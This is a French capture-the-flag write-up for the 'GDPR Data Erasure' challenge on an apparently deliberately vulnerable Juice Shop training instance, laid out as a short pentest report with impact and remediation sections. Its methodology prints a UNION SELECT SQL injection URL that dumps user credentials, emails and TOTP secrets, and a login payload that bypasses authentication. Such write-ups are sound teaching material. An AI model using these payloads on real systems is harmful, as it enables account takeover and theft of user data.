# [GDPR Data Erasure]

## 1. Méthodologie
*Description étape par étape de l'attaque.*

**Outils utilisés :** [Navigateur Web.]
**Techniques utilisées :** [Injection SQL (SQLi), Authentication Bypass.]

**Étapes de reproduction :**

1. Identification de l'adresse email de la victime dans la base de données (via cet url : https://ctf.juice.cyber.epitest.eu/rest/products/search?q=qwert%27))%20UNION%20SELECT%201,username,password,email,role,totpSecret,7,8,9%20FROM%20Users%20--%20- ) : chris.pike@juice-sh.op.

2. Saisie de l'adresse email suivie d'une injection SQL spécialement conçue pour ignorer la vérification du mot de passe (Payload saisi dans le champ email : chris.pike@juice-sh.op' OR 1=1 --).

---

## 2. Analyse de la Vulnérabilité
*Détails techniques sur la faille exploitée.*

* **Nom de la vulnérabilité :** [Injection SQL.]
* **Composant affecté :** [Page Login]
* **Niveau de sévérité estimé :** [Critique]

---

## 3. Risques et Impact
*Pourquoi cette faille est-elle dangereuse pour le business ?*

* **Impact Business :** [Atteinte grave à la réputation, vol de données de compte]
* **Risques potentiels :** [Un attaquant pourrait automatiser cette attaque pour voler massivement toutes données des comptes de la base de données]

---

## 4. Actions et Remédiations
*Comment corriger et prévenir cette faille.*

* **Correctifs suggérés :** [Corriger la faille SQL]
* **Bonnes pratiques de sécurité :** [Vérifier que l'email entré correspond bien au format attendu et ne contient pas de caractères suspects (', --), Supprimer les données des comptes supprimés de la db]